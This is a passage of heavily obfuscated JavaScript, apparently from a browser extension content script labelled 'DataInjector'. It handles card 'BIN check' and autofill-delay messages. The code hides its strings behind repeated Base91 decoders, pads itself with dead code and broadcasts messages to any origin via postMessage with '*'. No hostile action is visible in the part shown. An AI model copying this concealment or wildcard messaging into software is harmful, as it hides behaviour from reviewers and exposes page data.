                'E#NQiG(]PX9gO&4oD0H.WxCUK`b=1m)pJ}/fq5ykaTj6nel+3Y,Br?8z^dL$%:"2!@[R_SwM{~htF*|vVcI7s>Z;uA<',
              encodedText,
              encodedLength,
              outputBytes,
              valueBuffer,
              bitBuffer,
              lastValue,
              charIndex;
            encodedText = "" + (callArgumentAlt || "");
            encodedLength = encodedText.length;
            outputBytes = [];
            valueBuffer = 0;
            bitBuffer = 0;
            lastValue = -1;
            for (charIndex = 0; charIndex < encodedLength; charIndex++) {
              var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
              if (charToValue === -1) continue;
              if (lastValue < 0) {
                lastValue = charToValue;
              } else {
                lastValue += charToValue * 91;
                valueBuffer |= lastValue << bitBuffer;
                bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
                do {
                  outputBytes.push(valueBuffer & 255);
                  valueBuffer >>= 8;
                  bitBuffer -= 8;
                } while (bitBuffer > 7);
                lastValue = -1;
              }
            }
            if (lastValue > -1) {
              outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
            }
            return i4mzzn9(outputBytes);
          }
          /*
           * SUMMARY: Decodes a cached string using Base91 encoding.
           */
          function getDecodedString(encodedKey) {
            if (typeof stringCache[encodedKey] === "undefined") {
              return (stringCache[encodedKey] = addedListenerHandlerAlt(charCode[encodedKey]));
            }
            return stringCache[encodedKey];
          }
          if (formField.type === "BIN_CHECK_RESULT") {
            window.postMessage(formField, "*");
            callback({
              ["status"]: "success",
            });
          } else {
            /*
             * SUMMARY: Decodes base91 encoded data into bytes.
             */
            function addedListenerHandlerNext(callArgumentAlt) {
              var base91Alphabet =
                  'Sz[/y!}P`V<qMiC#~DudIUoF&;%WAnxbha(EZLH|8:]jv9{+@wcerK>?Q,Jl=5X$).s10k3GN4gO_6ptfTRm*B^"2Y7',
                encodedText,
                encodedLength,
                outputBytes,
                valueBuffer,
                bitBuffer,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentAlt || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              valueBuffer = 0;
              bitBuffer = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var charToValue = base91Alphabet.indexOf(encodedText[charIndex]);
                if (charToValue === -1) continue;
                if (lastValue < 0) {
                  lastValue = charToValue;
                } else {
                  lastValue += charToValue * 91;
                  valueBuffer |= lastValue << bitBuffer;
                  bitBuffer += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(valueBuffer & 255);
                    valueBuffer >>= 8;
                    bitBuffer -= 8;
                  } while (bitBuffer > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((valueBuffer | (lastValue << bitBuffer)) & 255);
              }
              return i4mzzn9(outputBytes);
            }
            /*
             * SUMMARY: Decodes a cached encoded key if not already decoded.
             */
            function getDecodedString(encodedKey) {
              if (typeof stringCache[encodedKey] === "undefined") {
                return (stringCache[encodedKey] = addedListenerHandlerNext(charCode[encodedKey]));
              }
              return stringCache[encodedKey];
            }
            if (formField.type === "AUTOFILL_DELAY_UPDATED" && typeof formField.delay === "number") {
              /*
               * SUMMARY: Decodes base91 encoded data into bytes.
               */
              function addedListenerHandlerVariant(callArgumentAlt) {
                var base91Alphabet =
                    '~NAPBW|t,S:_mswQL1hFo9Min$8TE.O3xG+>Ce[I%r6]5&Jd)0v*/{gz;Xy`lYuqjk(ZV7fa@b=4#!}?K^DUR<H2p"c',
                  encodedText,
                  encodedLength,
                  outputBytes,
                  valueBuffer,
                  bufferSize,
                  lastValue,
                  charIndex;
                encodedText = "" + (callArgumentAlt || "");
                encodedLength = encodedText.length;
                outputBytes = [];
                valueBuffer = 0;
                bufferSize = 0;
                lastValue = -1;
                for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                  var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                  if (charToIndex === -1) continue;
                  if (lastValue < 0) {
                    lastValue = charToIndex;
                  } else {
                    lastValue += charToIndex * 91;
                    valueBuffer |= lastValue << bufferSize;
                    bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                    do {
                      outputBytes.push(valueBuffer & 255);
                      valueBuffer >>= 8;
                      bufferSize -= 8;
                    } while (bufferSize > 7);
                    lastValue = -1;
                  }
                }
                if (lastValue > -1) {
                  outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                }
                return i4mzzn9(outputBytes);
              }
              /*
               * SUMMARY: Returns cached decoded string or decodes and caches it.
               */
              function getDecodedString(encodedKey) {
                if (typeof stringCache[encodedKey] === "undefined") {
                  return (stringCache[encodedKey] = addedListenerHandlerVariant(charCode[encodedKey]));
                }
                return stringCache[encodedKey];
              }
              try {
                /*
                 * SUMMARY: Decodes base91 encoded data into bytes.
                 */
                function addedListenerHandlerExtra(callArgumentAlt) {
                  var base91Alphabet =
                      'KzpZOSoAdsQUcBnPHgaTFtIL<b~(i}1GRDkV>95Xx.]2f{NEvq:_W7;=,?%/h8@y$mw*J!l&6|jYC)04#"rMe^3[`u+',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    valueBuffer,
                    bufferSize,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentAlt || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  valueBuffer = 0;
                  bufferSize = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (charToIndex === -1) continue;
                    if (lastValue < 0) {
                      lastValue = charToIndex;
                    } else {
                      lastValue += charToIndex * 91;
                      valueBuffer |= lastValue << bufferSize;
                      bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(valueBuffer & 255);
                        valueBuffer >>= 8;
                        bufferSize -= 8;
                      } while (bufferSize > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                  }
                  return i4mzzn9(outputBytes);
                }
                /*
                 * SUMMARY: Returns cached decoded string or decodes and caches it.
                 */
                function getDecodedString(encodedKey) {
                  if (typeof stringCache[encodedKey] === "undefined") {
                    return (stringCache[encodedKey] = addedListenerHandlerExtra(charCode[encodedKey]));
                  }
                  return stringCache[encodedKey];
                }
                if ("zpWclyi" in helper) {
                  addedListenerHandlerSecond();
                }
                /*
                 * SUMMARY: Builds a log of item lengths in a sequence.
                 */
                function addedListenerHandlerSecond() {
                  var callArgumentAlt =
                      /*
                       * SUMMARY: Runs a block of module logic. Takes 3 arguments (callArgumentNext, items, items_2). Returns computed values.
                       */
                      function (callArgumentNext, items, items_2) {
                        var resultMap = {};
                        if (items_2.length !== callArgumentNext.length + items.length) return false;
                        return callbackFnAlt(callArgumentNext, items, items_2, 0, 0, 0, resultMap);
                      },
                    callbackFnAlt;
                  /*
                   * SUMMARY: Runs a block of module logic. Takes 6 arguments (callArgumentNext, inputItem, items, arg_3_2, arg_4_2, arg_5_2). Returns computed values.
                   */
                  callbackFnAlt = function (callArgumentNext, inputItem, items, arg_3_2, arg_4_2, arg_5_2, arg_6_2) {
                    var isMatch = false;
                    if (arg_5_2 >= items.length) return !0x0;
                    if (arg_6_2["" + arg_3_2 + arg_4_2 + arg_5_2] !== void 0x0)
                      return arg_6_2["" + arg_3_2 + arg_4_2 + arg_5_2];
                    if (items[arg_5_2] === callArgumentNext[arg_3_2] && items[arg_5_2] === inputItem[arg_4_2]) {
                      isMatch =
                        callbackFnAlt(callArgumentNext, inputItem, items, arg_3_2 + 1, arg_4_2, arg_5_2 + 1, arg_6_2) ||
                        callbackFnAlt(callArgumentNext, inputItem, items, arg_3_2, arg_4_2 + 1, arg_5_2 + 1, arg_6_2);
                    } else if (items[arg_5_2] === callArgumentNext[arg_3_2]) {
                      isMatch = callbackFnAlt(
                        callArgumentNext,
                        inputItem,
                        items,
                        arg_3_2 + 1,
                        arg_4_2,
                        arg_5_2 + 1,
                        arg_6_2,
                      );
                    } else if (items[arg_5_2] === inputItem[arg_4_2]) {
                      isMatch = callbackFnAlt(
                        callArgumentNext,
                        inputItem,
                        items,
                        arg_3_2,
                        arg_4_2 + 1,
                        arg_5_2 + 1,
                        arg_6_2,
                      );
                    }
                    arg_6_2["" + arg_3_2 + arg_4_2 + arg_5_2] = isMatch;
                    return isMatch;
                  };
                  console.log(callArgumentAlt);
                }
                localStorage.setItem("backup_autofill_delay", formField.delay.toString());
              } catch (vIdVia) {
                /*
                 * SUMMARY: Decodes base91 encoded data into bytes.
                 */
                function addedListenerHandlerExtra(callArgumentAlt) {
                  var base91Alphabet =
                      'aHPVbrR0BW%3zjh(^M`CA4sS,iyJ6dnx[;:w#?N79=kvO)flm@Y&GF<"+QI1g}|]$*>2XucToLp.{D_e!/8q~5KtZEU',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    valueBuffer,
                    bufferSize,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentAlt || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  valueBuffer = 0;
                  bufferSize = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var charToIndex = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (charToIndex === -1) continue;
                    if (lastValue < 0) {
                      lastValue = charToIndex;
                    } else {
                      lastValue += charToIndex * 91;
                      valueBuffer |= lastValue << bufferSize;
                      bufferSize += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(valueBuffer & 255);
                        valueBuffer >>= 8;
                        bufferSize -= 8;
                      } while (bufferSize > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((valueBuffer | (lastValue << bufferSize)) & 255);
                  }
                  return i4mzzn9(outputBytes);
                }
                /*
                 * SUMMARY: Returns cached decoded string or decodes and caches it.
                 */
                function getDecodedString(encodedKey) {
                  if (typeof stringCache[encodedKey] === "undefined") {
                    return (stringCache[encodedKey] = addedListenerHandlerExtra(charCode[encodedKey]));
                  }
                  return stringCache[encodedKey];
                }
                console.error("[DataInjector] Failed to update localStorage:", vIdVia);
              }
              window.postMessage(
                {
                  ["type"]: "AUTOFILL_DELAY_RESPONSE",
                  ["delay"]: formField.delay,
                },
                "*",
              );
              callback({
                ["status"]: "success",
              });
            }
          }
        }
      },
    );
    internalHelperExtra();
  }
)();
